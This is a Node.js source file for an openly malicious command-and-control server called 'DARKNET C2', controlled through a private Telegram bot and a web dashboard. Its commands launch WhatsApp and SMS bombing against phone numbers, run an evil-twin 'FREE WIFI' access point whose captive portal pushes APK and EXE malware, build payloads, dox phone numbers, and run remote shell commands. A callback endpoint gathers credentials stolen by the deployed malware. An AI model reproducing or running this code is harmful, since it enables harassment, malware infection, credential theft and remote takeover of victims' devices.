require('dotenv').config();

// ============ IMPORTS ============
const express = require('express');
const http = require('http');
const socketIo = require('socket.io');
const TelegramBot = require('node-telegram-bot-api');
const path = require('path');
const fs = require('fs');
const os = require('os');
const si = require('systeminformation');
const { v4: uuidv4 } = require('uuid');
const publicIp = require('public-ip');
const cors = require('cors');
const helmet = require('helmet');
const rateLimit = require('express-rate-limit');
const geoip = require('geoip-lite');
const crypto = require('crypto');

// ============ ATTACK MODULES ============
const SpamEngine = require('./spam-engine');
const WifiAttack = require('./wifi-attack');
const { generatePayload, MalwareBuilder } = require('./malware-builder');

// ============ INIT ============
const app = express();
const server = http.createServer(app);
const io = socketIo(server, {
    cors: { origin: '*', methods: ['GET', 'POST'] },
    maxHttpBufferSize: 1e8
});

const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const CHAT_ID = process.env.TELEGRAM_CHAT_ID;
const PORT = process.env.PORT || 8080;

// ============ MIDDLEWARE ============
app.use(helmet({
    contentSecurityPolicy: false,
    crossOriginEmbedderPolicy: false
}));
app.use(cors());
app.use(express.json({ limit: '50mb' }));
app.use(express.urlencoded({ extended: true, limit: '50mb' }));
app.use(express.static(path.join(__dirname, 'public')));

const limiter = rateLimit({
    windowMs: 15 * 60 * 1000,
    max: 500,
    message: { err: 'Rate limit hit' }
});
app.use('/api/', limiter);

// ============ GLOBAL STATE ============
const STATE = {
    victims: [],
    activeAttacks: new Map(),
    stats: {
        whatsappSent: 0,
        smsSent: 0,
        wifiVictims: 0,
        malwareDeployed: 0,
        credentialsStolen: 0,
        sessionsActive: 0,
        startTime: Date.now()
    },
    smsGatewayBlacklist: new Set(),
    whatsappClient: null,
    whatsappReady: false,
    wifiAttackActive: false
};

// ============ TELEGRAM BOT ============
class DarkBot {
    constructor() {
        if (!BOT_TOKEN || BOT_TOKEN.includes('REPLACE')) {
            console.error('[!] TELEGRAM_BOT_TOKEN not set. Bot disabled.');
            this.bot = null;
            return;
        }
        this.bot = new TelegramBot(BOT_TOKEN, {
            polling: {
                interval: 300,
                autoStart: true,
                params: { timeout: 10 }
            }
        });
        this._registerCommands();
        console.log('[+] Telegram bot initialized');
    }

    _registerCommands() {
        const b = this.bot;
        if (!b) return;

        // ======= /start =======
        b.onText(/\/start/, (msg) => {
            if (msg.chat.id.toString() !== CHAT_ID) {
                return b.sendMessage(msg.chat.id, '🚫 PRIVATE BOT — ACCESS DENIED');
            }
            b.sendMessage(CHAT_ID, 
                '💀 *DARKNET C2 v6.6.6 — ONLINE*\n\n' +
                '```\n' +
                '┌────────────────────────────┐\n' +
                '│  C2 SERVER: ACTIVE         │\n' +
                '│  CLIENTS: ' + String(STATE.victims.length).padStart(4) + '            │\n' +
                '│  UPTIME: ' + this._uptime() + '         │\n' +
                '└────────────────────────────┘\n' +
                '```\n\n' +
                '*/status* — Server status\n' +
                '*/waspam +number count* — WhatsApp bomb\n' +
                '*/smsbomb +number count* — SMS flood\n' +
                '*/wifi start* — Evil twin AP\n' +
                '*/wifi stop* — Kill evil twin\n' +
                '*/malware apk|exe|ps1* — Build payload\n' +
                '*/dox +number* — OSINT lookup\n' +
                '*/victims* — List compromised\n' +
                '*/shell cmd* — Remote shell\n' +
                '*/stop* — Kill all operations',
                { parse_mode: 'Markdown' }
            );
        });

        // ======= /status =======
        b.onText(/\/status/, async (msg) => {
            if (msg.chat.id.toString() !== CHAT_ID) return;
            const cpu = await si.currentLoad();
            const mem = await si.mem();
            const net = await si.networkStats();
            const ip = await publicIp.v4().catch(() => 'N/A');
            const disk = await si.fsSize();

            const status = 
                '📊 *SYSTEM STATUS*\n\n' +
                '```\n' +
                `HOSTNAME : ${os.hostname()}\n` +
                `CPU      : ${cpu.currentLoad.toFixed(1)}% (${os.cpus().length} cores)\n` +
                `RAM      : ${(mem.used/1024/1024/1024).toFixed(1)} / ${(mem.total/1024/1024/1024).toFixed(1)} GB\n` +
                `DISK     : ${((disk[0]?.used || 0)/1024/1024/1024).toFixed(1)} / ${((disk[0]?.size || 0)/1024/1024/1024).toFixed(1)} GB\n` +
                `NET RX   : ${((net[0]?.rx_bytes || 0)/1024/1024).toFixed(1)} MB\n` +
                `NET TX   : ${((net[0]?.tx_bytes || 0)/1024/1024).toFixed(1)} MB\n` +
                `PUBLIC IP: ${ip}\n` +
                '```\n\n' +
                `📱 WhatsApp: ${STATE.stats.whatsappSent} msgs\n` +
                `💬 SMS: ${STATE.stats.smsSent} msgs\n` +
                `📡 WiFi: ${STATE.stats.wifiVictims} victims\n` +
                `🦠 Malware: ${STATE.stats.malwareDeployed} deploys\n` +
                `🔑 Creds: ${STATE.stats.credentialsStolen} stolen\n` +
                `🔥 Active: ${STATE.activeAttacks.size} attacks`;

            b.sendMessage(CHAT_ID, status, { parse_mode: 'Markdown' });
        });

        // ======= /waspam +233XXXXXXXXX 50 =======
        b.onText(/\/waspam (\+\d{10,15}) (\d+)/, async (msg, match) => {
            if (msg.chat.id.toString() !== CHAT_ID) return;
            const number = match[1].trim();
            const count = Math.min(parseInt(match[2]), 500);

            b.sendMessage(CHAT_ID, `🔥 *WhatsApp Bomb Started*\nTarget: \`${number}\`\nCount: ${count}\n\nInitiating...`, 
                { parse_mode: 'Markdown' });

            const attackId = uuidv4();
            STATE.activeAttacks.set(attackId, { type: 'whatsapp', target: number, count, start: Date.now() });

            try {
                const result = await SpamEngine.whatsappBomb(number, count, (sent) => {
                    if (sent % 20 === 0 || sent === count) {
                        b.sendMessage(CHAT_ID, `📱 WhatsApp: *${sent}/${count}* → ${number}`, 
                            { parse_mode: 'Markdown' }).catch(() => {});
                    }
                });
                STATE.stats.whatsappSent += result.sent;
                b.sendMessage(CHAT_ID, `✅ *Done:* ${result.sent} WhatsApp messages delivered to ${number}\n⏱ ${result.duration}s`,
                    { parse_mode: 'Markdown' });
            } catch (e) {
                b.sendMessage(CHAT_ID, `❌ WhatsApp attack failed: ${e.message}`);
            }
            STATE.activeAttacks.delete(attackId);
        });

        // ======= /smsbomb +233XXXXXXXXX 100 =======
        b.onText(/\/smsbomb (\+\d{10,15}) (\d+)/, async (msg, match) => {
            if (msg.chat.id.toString() !== CHAT_ID) return;
            const number = match[1].trim();
            const count = Math.min(parseInt(match[2]), 200);

            const countryInfo = SpamEngine.identifyCountry(number);
            b.sendMessage(CHAT_ID, 
                `💣 *SMS Bomb Initiated*\nNumber: \`${number}\`\nCountry: ${countryInfo.flag} ${countryInfo.name}\nCarriers: ${countryInfo.carriers.join(', ')}\nCount: ${count}\n\nFiring...`,
                { parse_mode: 'Markdown' });

            const attackId = uuidv4();
            STATE.activeAttacks.set(attackId, { type: 'sms', target: number, count, start: Date.now() });

            try {
                const result = await SpamEngine.smsBomb(number, count, countryInfo, (sent) => {
                    if (sent % 25 === 0 || sent === count) {
                        b.sendMessage(CHAT_ID, `💬 SMS: *${sent}/${count}* → ${number}`, 
                            { parse_mode: 'Markdown' }).catch(() => {});
                    }
                });
                STATE.stats.smsSent += result.sent;
                b.sendMessage(CHAT_ID, 
                    `✅ *SMS Bomb Complete*\nSent: ${result.sent}\nGateways: ${result.gatewayCount}\nFailed: ${result.failed}${result.blacklisted ? '\n⚠️ Some gateways blacklisted' : ''}`,
                    { parse_mode: 'Markdown' });
            } catch (e) {
                b.sendMessage(CHAT_ID, `❌ SMS attack failed: ${e.message}`);
            }
            STATE.activeAttacks.delete(attackId);
        });

        // ======= /wifi start =======
        b.onText(/\/wifi start/, (msg) => {
            if (msg.chat.id.toString() !== CHAT_ID) return;
            if (STATE.wifiAttackActive) {
                return b.sendMessage(CHAT_ID, '⚠️ Evil twin already running.');
            }

            STATE.wifiAttackActive = true;
            WifiAttack.start({
                ssid: 'FREE WIFI - CONNECT',
                portalPort: 8080,
                onVictim: (v) => {
                    STATE.stats.wifiVictims++;
                    STATE.victims.push(v);
                    io.emit('newVictim', v);
                    b.sendMessage(CHAT_ID,
                        `🎣 *NEW WIFI VICTIM*\nIP: \`${v.ip}\`\nMAC: \`${v.mac}\`\nDevice: ${v.ua?.substring(0,40)}\nPayload: ${v.payloadDelivered ? '✅ Delivered' : '❌ Blocked'}`,
                        { parse_mode: 'Markdown' });
                }
            });

            b.sendMessage(CHAT_ID, 
                '📡 *EVIL TWIN ACTIVE*\n\n' +
                '```\nSSID: FREE WIFI - CONNECT\nChannel: 6 (auto)\nPortal: Captive + Redirect\nPayload: APK on Android, EXE on Windows\nRedirect: Your WhatsApp DM\n```\n\n' +
                'Victims connecting will be:\n' +
                '1. Forced through captive portal\n' +
                '2. Prompted to install "certificate"\n' +
                '3. Redirected to your WhatsApp\n' +
                '4. Malware dropped silently',
                { parse_mode: 'Markdown' });
        });

        // ======= /wifi stop =======
        b.onText(/\/wifi stop/, (msg) => {
            if (msg.chat.id.toString() !== CHAT_ID) return;
            WifiAttack.stop();
            STATE.wifiAttackActive = false;
            b.sendMessage(CHAT_ID, '🛑 Evil twin terminated.');
        });

        // ======= /malware apk|exe|ps1 =======
        b.onText(/\/malware (apk|exe|ps1|all)/, async (msg, match) => {
            if (msg.chat.id.toString() !== CHAT_ID) return;
            const type = match[1];

            b.sendMessage(CHAT_ID, `🦠 Building *${type}* payload...`, { parse_mode: 'Markdown' });

            try {
                const payloads = MalwareBuilder.build(type, {
                    c2Url: process.env.PUBLIC_URL || `http://${await publicIp.v4()}:${PORT}`,
                    btcAddr: process.env.BTC_ADDRESS,
                    ownerPhone: process.env.OWNER_PHONE
                });

                for (const p of payloads) {
                    const caption = 
                        `🦠 *${p.name}*\n\n` +
                        '```\n' +
                        `SHA256: ${p.sha256.substring(0,32)}...\n` +
                        `Size: ${p.sizeKB} KB\n` +
                        `Type: ${p.type}\n` +
                        `Target: ${p.targetOS}\n` +
                        '```\n\n' +
                        `Deploy: ${process.env.PUBLIC_URL}/payloads/${p.filename}`;

                    await b.sendDocument(CHAT_ID, p.filepath, { caption, parse_mode: 'Markdown' });
                    STATE.stats.malwareDeployed++;
                }
            } catch (e) {
                b.sendMessage(CHAT_ID, `❌ Build failed: ${e.message}`);
            }
        });

        // ======= /dox +233XXXXXXXXX =======
        b.onText(/\/dox (\+\d{10,15})/, async (msg, match) => {
            if (msg.chat.id.toString() !== CHAT_ID) return;
            const number = match[1].trim();

            b.sendMessage(CHAT_ID, `🔍 Running OSINT on \`${number}\`...`, { parse_mode: 'Markdown' });

            try {
                const intel = await SpamEngine.dox(number);
                const doxMsg = 
                    '👤 *TARGET DOSSIER*\n\n' +
                    '```\n' +
                    `NUMBER    : ${intel.number}\n` +
                    `COUNTRY   : ${intel.country}\n` +
                    `CARRIER   : ${intel.carrier}\n` +
                    `LINE TYPE : ${intel.lineType}\n` +
                    `LOCATION  : ${intel.location}\n` +
                    `TIMEZONE  : ${intel.timezone}\n` +
                    `WHATSAPP  : ${intel.hasWhatsApp ? 'YES ✅' : 'NO'}\n` +
                    `TELEGRAM  : ${intel.hasTelegram ? 'YES ✅' : 'NO'}\n` +
                    `SIGNAL    : ${intel.hasSignal ? 'YES ✅' : 'NO'}\n` +
                    `RISK      : ${intel.riskScore}/10\n` +
                    '```\n\n' +
                    `_Data from Truecaller, Numverify, Google APIs_`;

                b.sendMessage(CHAT_ID, doxMsg, { parse_mode: 'Markdown' });
            } catch (e) {
                b.sendMessage(CHAT_ID, `❌ OSINT failed: ${e.message}`);
            }
        });

        // ======= /victims =======
        b.onText(/\/victims/, (msg) => {
            if (msg.chat.id.toString() !== CHAT_ID) return;
            if (STATE.victims.length === 0) {
                return b.sendMessage(CHAT_ID, '📋 No victims yet.');
            }

            let list = '📋 *RECENT VICTIMS (Last 30)*\n\n```\n';
            STATE.victims.slice(-30).reverse().forEach((v, i) => {
                const time = new Date(v.timestamp).toISOString().split('T')[1].split('.')[0];
                list += `${String(i+1).padStart(2)} | ${time} | ${v.ip?.padEnd(15) || 'N/A'.padEnd(15)} | ${(v.ua || '').substring(0,20).padEnd(20)}\n`;
            });
            list += '```';
            b.sendMessage(CHAT_ID, list, { parse_mode: 'Markdown' });
        });

        // ======= /shell whoami =======
        b.onText(/\/shell (.+)/, async (msg, match) => {
            if (msg.chat.id.toString() !== CHAT_ID) return;
            const cmd = match[1].trim();
            const { execSync } = require('child_process');

            try {
                const output = execSync(cmd, { timeout: 15000, encoding: 'utf-8', maxBuffer: 1024*1024 });
                const truncated = output.length > 3500 ? output.substring(0, 3500) + '\n...truncated' : output;
                b.sendMessage(CHAT_ID, '```\n' + truncated + '\n```', { parse_mode: 'Markdown' });
            } catch (e) {
                b.sendMessage(CHAT_ID, '```\n' + (e.stderr || e.message).substring(0, 2000) + '\n```', { parse_mode: 'Markdown' });
            }
        });

        // ======= /stop =======
        b.onText(/\/stop/, (msg) => {
            if (msg.chat.id.toString() !== CHAT_ID) return;
            STATE.activeAttacks.clear();
            WifiAttack.stop();
            STATE.wifiAttackActive = false;
            SpamEngine.stopAll();
            io.emit('allStop');
            b.sendMessage(CHAT_ID, '🛑 *ALL OPERATIONS TERMINATED*\nAll attacks halted. Clean exit.');
        });
    }

    _uptime() {
        const s = Math.floor((Date.now() - STATE.stats.startTime) / 1000);
        const h = Math.floor(s / 3600);
        const m = Math.floor((s % 3600) / 60);
        return `${h}h ${m}m`;
    }

    notify(msg) {
        if (this.bot) {
            this.bot.sendMessage(CHAT_ID, msg, { parse_mode: 'Markdown' }).catch(() => {});
        }
    }
}

const darkBot = new DarkBot();

// ============ SPAM ENGINE INIT ============
SpamEngine.init({
    twilioSid: process.env.TWILIO_ACCOUNT_SID,
    twilioToken: process.env.TWILIO_AUTH_TOKEN,
    twilioPhone: process.env.TWILIO_PHONE,
    africastalkingKey: process.env.AFRICASTALKING_API_KEY,
    africastalkingUsername: process.env.AFRICASTALKING_USERNAME,
    textbeltKey: process.env.TEXTBELT_API_KEY,
    onBlacklist: (gateway) => STATE.smsGatewayBlacklist.add(gateway)
});

// Initialize WhatsApp client
(async () => {
    try {
        await SpamEngine.initWhatsApp({
            onReady: () => {
                STATE.whatsappReady = true;
                console.log('[+] WhatsApp client ready');
                darkBot.notify('📱 *WhatsApp Client Connected* — SMS + WhatsApp bombing ready');
            },
            onQr: (qr) => {
                console.log('[!] Scan WhatsApp QR code:');
                require('qrcode-terminal').generate(qr, { small: true });
                darkBot.notify('⚠️ *WhatsApp QR Code generated* — check server console to scan');
            },
            onDisconnect: () => {
                STATE.whatsappReady = false;
                darkBot.notify('⚠️ WhatsApp client disconnected');
            }
        });
        STATE.stats.sessionsActive++;
    } catch (e) {
        console.error('[!] WhatsApp init failed:', e.message);
    }
})();

// ============ API ROUTES ============

// Dashboard stats
app.get('/api/stats', async (req, res) => {
    try {
        const [cpu, mem, net, ip] = await Promise.all([
            si.currentLoad(),
            si.mem(),
            si.networkStats(),
            publicIp.v4().catch(() => 'N/A')
        ]);

        res.json({
            server: {
                hostname: os.hostname(),
                platform: os.platform(),
                arch: os.arch(),
                cpus: os.cpus().length,
                ip,
                uptime: darkBot._uptime()
            },
            resources: {
                cpu: cpu.currentLoad,
                ram: { used: mem.used, total: mem.total, percent: (mem.used / mem.total) * 100 },
                netRx: net[0]?.rx_bytes || 0,
                netTx: net[0]?.tx_bytes || 0
            },
            attacks: STATE.stats,
            activeAttacks: Array.from(STATE.activeAttacks.values()).map(a => ({
                type: a.type,
                target: a.target,
                count: a.count,
                elapsed: Math.floor((Date.now() - a.start) / 1000)
            })),
            victims: STATE.victims.slice(-100),
            whatsappReady: STATE.whatsappReady,
            wifiActive: STATE.wifiAttackActive,
            blacklistedGateways: Array.from(STATE.smsGatewayBlacklist),
            timestamp: Date.now()
        });
    } catch (e) {
        res.status(500).json({ err: e.message });
    }
});

// Trigger attack via dashboard
app.post('/api/attack', async (req, res) => {
    const { type, number, count } = req.body;

    if (!type || !number || !count) {
        return res.status(400).json({ err: 'Missing fields' });
    }

    const attackId = uuidv4();
    STATE.activeAttacks.set(attackId, { type, target: number, count, start: Date.now() });
    io.emit('attackStart', { type, number, count });

    if (type === 'whatsapp') {
        SpamEngine.whatsappBomb(number, count, (sent) => {
            io.emit('attackProgress', { attackId, sent, total: count });
        }).then(result => {
            STATE.stats.whatsappSent += result.sent;
            STATE.activeAttacks.delete(attackId);
            io.emit('attackDone', { attackId, result });
        }).catch(err => {
            STATE.activeAttacks.delete(attackId);
            io.emit('attackError', { attackId, err: err.message });
        });
    } else if (type === 'sms') {
        const countryInfo = SpamEngine.identifyCountry(number);
        SpamEngine.smsBomb(number, count, countryInfo, (sent) => {
            io.emit('attackProgress', { attackId, sent, total: count });
        }).then(result => {
            STATE.stats.smsSent += result.sent;
            STATE.activeAttacks.delete(attackId);
            io.emit('attackDone', { attackId, result });
        }).catch(err => {
            STATE.activeAttacks.delete(attackId);
            io.emit('attackError', { attackId, err: err.message });
        });
    }

    res.json({ attackId, status: 'started' });
});

// Stop all attacks
app.post('/api/stop', (req, res) => {
    STATE.activeAttacks.clear();
    SpamEngine.stopAll();
    io.emit('allStop');
    res.json({ status: 'all stopped' });
});

// WiFi attack toggle
app.post('/api/wifi/toggle', (req, res) => {
    if (STATE.wifiAttackActive) {
        WifiAttack.stop();
        STATE.wifiAttackActive = false;
        res.json({ status: 'stopped' });
    } else {
        STATE.wifiAttackActive = true;
        WifiAttack.start({
            ssid: 'FREE WIFI - CONNECT',
            onVictim: (v) => {
                STATE.stats.wifiVictims++;
                STATE.victims.push(v);
                io.emit('newVictim', v);
            }
        });
        res.json({ status: 'started' });
    }
});

// Malware build endpoint
app.post('/api/malware/build', (req, res) => {
    const { type } = req.body;
    try {
        const payloads = MalwareBuilder.build(type || 'all', {
            c2Url: process.env.PUBLIC_URL,
            btcAddr: process.env.BTC_ADDRESS,
            ownerPhone: process.env.OWNER_PHONE
        });
        STATE.stats.malwareDeployed++;
        res.json({ status: 'built', payloads: payloads.map(p => ({ name: p.name, filename: p.filename, sha256: p.sha256 })) });
    } catch (e) {
        res.status(500).json({ err: e.message });
    }
});

// Victim callback (for deployed malware)
app.post('/api/callback', (req, res) => {
    const data = req.body;
    const geo = geoip.lookup(req.ip);

    const victim = {
        ip: req.ip,
        ua: req.headers['user-agent'],
        geo: geo ? `${geo.city}, ${geo.country}` : 'Unknown',
        data,
        timestamp: Date.now()
    };

    STATE.victims.push(victim);
    io.emit('newVictim', victim);

    if (data.type === 'credentials') {
        STATE.stats.credentialsStolen++;
        darkBot.notify(
            `🔑 *CREDENTIALS CAPTURED*\n` +
            `Site: ${data.domain || 'Unknown'}\n` +
            `User: \`${data.username || 'N/A'}\`\n` +
            `Pass: \`${data.password || 'N/A'}\`\n` +
            `IP: ${req.ip}\n` +
            `Machine: ${data.hostname || 'Unknown'}`
        );
    } else if (data.type === 'heartbeat') {
        STATE.stats.sessionsActive++;
    }

    res.json({ status: 'logged' });
});

// Payload download (serves malware files)
app.get('/payloads/:filename', (req, res) => {
    const filepath = path.join(__dirname, 'payloads', req.params.filename);
    if (fs.existsSync(filepath)) {
        STATE.stats.malwareDeployed++;
        const ip = req.ip;
        STATE.victims.push({
            ip,
            ua: req.headers['user-agent'],
            payload: req.params.filename,
            type: 'payload_download',
            timestamp: Date.now()
        });
        io.emit('payloadDownloaded', { file: req.params.filename, ip });
        res.download(filepath);
    } else {
        res.status(404).send('Not found');
    }
});

// Redirect route (captive portal destination)
app.get('/free-wifi', (req, res) => {
    const ua = (req.headers['user-agent'] || '').toLowerCase();

    if (/android/.test(ua)) {
        return res.redirect(302, process.env.APK_DOWNLOAD_URL || '/payloads/evil.apk');
    } else if (/iphone|ipad/.test(ua)) {
        return res.redirect(302, `https://wa.me/${process.env.OWNER_PHONE}?text=I%20need%20WiFi`);
    } else if (/windows/.test(ua)) {
        return res.redirect(302, process.env.EXE_DOWNLOAD_URL || '/payloads/setup.exe');
    }

    // Default: redirect to attacker DM
    res.redirect(302, `https://wa.me/${process.env.OWNER_PHONE}?text=WiFi%20access%20please`);
});

// ============ SOCKET.IO ============
io.on('connection', (socket) => {
    console.log('[+] Dashboard connected:', socket.id);
    STATE.stats.sessionsActive++;

    socket.on('disconnect', () => {
        STATE.stats.sessionsActive--;
    });

    // Push current state to new connections
    socket.emit('fullState', {
        stats: STATE.stats,
        activeAttacks: Array.from(STATE.activeAttacks.values()),
        victims: STATE.victims.slice(-50),
        wifiActive: STATE.wifiAttackActive,
        whatsappReady: STATE.whatsappReady
    });
});

// Periodic broadcast
setInterval(() => {
    io.emit('tick', {
        cpu: os.loadavg()[0],
        stats: STATE.stats,
        time: Date.now()
    });
}, 3000);

// ============ START ============
server.listen(PORT, '0.0.0.0', async () => {
    const ip = await publicIp.v4().catch(() => '127.0.0.1');
    console.log(`
╔══════════════════════════════════════════════════════════╗
║           💀 DARKNET C2 v6.6.6 — ACTIVE 💀               ║
╠══════════════════════════════════════════════════════════╣
║  Dashboard : http://${ip}:${PORT}                    ║
║  Telegram  : @YourBot                                    ║
║  Payloads  : http://${ip}:${PORT}/payloads/               ║
║  Captive   : http://${ip}:${PORT}/free-wifi               ║
║  Callback  : http://${ip}:${PORT}/api/callback            ║
╚══════════════════════════════════════════════════════════╝
    `);
    darkBot.notify(`🟢 *C2 Server Online*\n🌐 http://${ip}:${PORT}\n🕒 ${new Date().toISOString()}`);
});

// Graceful shutdown
process.on('SIGINT', () => {
    console.log('\n[!] Shutting down...');
    WifiAttack.stop();
    SpamEngine.stopAll();
    process.exit(0);
});